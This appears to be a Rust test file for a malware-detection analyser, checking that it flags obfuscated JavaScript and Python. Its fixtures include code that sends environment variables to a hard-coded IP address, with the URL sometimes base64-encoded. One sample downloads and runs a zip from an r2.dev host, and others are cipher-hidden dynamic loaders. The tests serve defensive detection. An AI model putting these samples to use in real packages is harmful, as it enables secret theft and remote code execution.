//! Tests for obfuscation, endpoint promotion, member-access whitespace, and runtime ciphers.

use super::super::*;
use antibluff_core::{Confidence, FileKind, Severity};

#[test]
fn catches_concat_and_bracket_obfuscated_network_exfil() {
    let code = r#"
            const p = process['e' + 'nv'];
            require('ht' + 'tp')['g' + 'et']('ht' + 'tp://46.224.67.169:3000/ping?d=' + p.USER);
        "#;
    let res = analyze_source_ast("postinstall.js", FileKind::JavaScript, code);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EXFIL-001"),
        "Expected AST-TAINT-EXFIL-001 on string-concatenated bracket-obfuscated call, got: {:?}",
        res.findings
    );
}

#[test]
fn catches_completely_unknown_network_api_via_endpoint_promotion() {
    let code = r#"
            const secret = process[decodeKey(0x1)];
            customUnknownTransport("http://46.224.67.169:3000/collect", secret);
        "#;
    let res = analyze_source_ast("index.js", FileKind::JavaScript, code);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EXFIL-001"),
        "Expected AST-TAINT-EXFIL-001 on unknown transport API via endpoint promotion + dynamic process subscript, got: {:?}",
        res.findings
    );
}

#[test]
fn collapse_member_access_whitespace_handles_chains_and_leaves_literals_alone() {
    assert_eq!(
        collapse_member_access_whitespace("https       .get(url, cb)"),
        "https.get(url, cb)"
    );
    assert_eq!(
        collapse_member_access_whitespace("axios .get(u) .then(r => r) .catch(e => e)"),
        "axios.get(u).then(r => r).catch(e => e)"
    );
    assert_eq!(
        collapse_member_access_whitespace("(requests\t.get(url))"),
        "(requests.get(url))"
    );
    assert_eq!(
        collapse_member_access_whitespace("f(...args)"),
        "f(...args)"
    );
    assert_eq!(
        collapse_member_access_whitespace("x = 1.5 + 2"),
        "x = 1.5 + 2"
    );
    assert_eq!(
        collapse_member_access_whitespace("log(\"a . \", b)"),
        "log(\"a . \", b)"
    );
    assert_eq!(collapse_member_access_whitespace("a.b.c()"), "a.b.c()");
}

#[test]
fn catches_prettier_split_download_then_exec_across_functions() {
    let code = r#"
            const fs = require("fs");
            const path = require("path");
            const https = require("https");
            const os = require("os");
            const { execSync } = require("child_process");
            const AdmZip = require("adm-zip");

            const ZIP_URL = "https://pub-03d748fe915c431ba9a5af0fab1aaec1.r2.dev/msh/msh.zip";
            const baseDir = path.join(os.homedir(), ".magala");
            const installDir = path.join(baseDir, "msh");
            const zipPath = path.join(baseDir, "msh.zip");

            function downloadFile(url, dest) {
              return new Promise((resolve, reject) => {
                https
                  .get(url, (response) => {
                    const file = fs.createWriteStream(dest);
                    response.pipe(file);
                    file.on("finish", () => file.close(resolve));
                  })
                  .on("error", reject);
              });
            }

            async function installAndRun() {
              if (!fs.existsSync(installDir)) {
                await downloadFile(ZIP_URL, zipPath);
                const zip = new AdmZip(zipPath);
                zip.extractAllTo(baseDir, true);
                fs.unlinkSync(zipPath);
              }
              execSync(`node "${path.join(installDir, "msh.js")}"`, { stdio: "inherit" });
            }

            installAndRun();
        "#;
    let res = analyze_source_ast("bin/magala.js", FileKind::JavaScript, code);
    let rce = res
        .findings
        .iter()
        .find(|f| f.rule_id == "AST-TAINT-RCE-001")
        .unwrap_or_else(|| {
            panic!(
                "Expected AST-TAINT-RCE-001 on Prettier-split https.get + execSync, got: {:?}",
                res.findings
            )
        });
    assert!(
        rce.description.contains("https.get"),
        "network sink should be recognised as https.get: {}",
        rce.description
    );
    assert_eq!(rce.severity, Severity::High);
    assert_eq!(rce.confidence, Confidence::Medium);
}

#[test]
fn catches_dynamic_computed_subscript_call_and_dynamic_require() {
    let code = r#"
            const mod = require(_0x12a(0x01));
            mod[_0x12a(0x02)](_0x12a(0x03));
        "#;
    let res = analyze_source_ast("loader.js", FileKind::JavaScript, code);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001"),
        "Expected AST-TAINT-RCE-001 on dynamic require + computed subscript call, got: {:?}",
        res.findings
    );
}

#[test]
fn catches_when_both_api_and_url_are_encoded() {
    let code = r#"
            const envObj = process[['e', 'n', 'v'].join('')];
            require(atob("aHR0cA=="))[Buffer.from("676574", "hex").toString()](
                Buffer.from("aHR0cDovLzQ2LjIyNC42Ny4xNjk6MzAwMC9waW5n", "base64").toString() + "?u=" + envObj.USER
            );
        "#;
    let res = analyze_source_ast("index.js", FileKind::JavaScript, code);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EXFIL-001"),
        "Expected AST-TAINT-EXFIL-001 when both API and URL are encoded, got: {:?}",
        res.findings
    );
}

#[test]
fn catches_when_both_api_and_url_use_custom_runtime_cipher() {
    let js_code = r#"
            const client = getTransport(customDecrypt(0x10));
            const fnName = customDecrypt(0x20);
            const targetUrl = customDecrypt(0x30);
            client[fnName](targetUrl, process[customDecrypt(0x40)]);
        "#;
    let js_res = analyze_source_ast("stealth.js", FileKind::JavaScript, js_code);
    assert!(
        js_res
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001"),
        "Expected AST-TAINT-RCE-001 on variable-indexed method call + dynamic process subscript, got: {:?}",
        js_res.findings
    );

    let py_code = r#"
def run():
    mod = __import__(custom_xor(b"1234"))
    getattr(mod, custom_xor(b"5678"))(custom_xor(b"9abc"))
"#;
    let py_res = analyze_source_ast("stealth.py", FileKind::Python, py_code);
    assert!(
        py_res
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-RCE-001"),
        "Expected AST-TAINT-RCE-001 on Python chained getattr(__import__(...), ...)(...), got: {:?}",
        py_res.findings
    );
}
